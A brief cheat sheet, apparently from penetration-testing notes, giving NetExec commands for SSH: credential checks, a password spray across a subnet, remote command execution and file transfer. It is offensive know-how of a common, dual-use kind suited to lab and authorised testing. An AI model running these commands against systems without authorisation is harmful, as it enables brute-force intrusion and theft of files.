# SSH Protocol

```bash
# Auth check
nxc ssh <ip> -u user -p pass
nxc ssh <ip> -u root -p pass         # Pwn3d! if root

# Password spray
nxc ssh 10.10.10.0/24 -u ~/users.txt -p ~/passwords.txt

# Execute command
nxc ssh <ip> -u user -p pass -x whoami

# File transfer
nxc ssh <ip> -u user -p pass --get-file /remote/file /local/file
nxc ssh <ip> -u user -p pass --put-file /local/file /remote/path/file
```

---
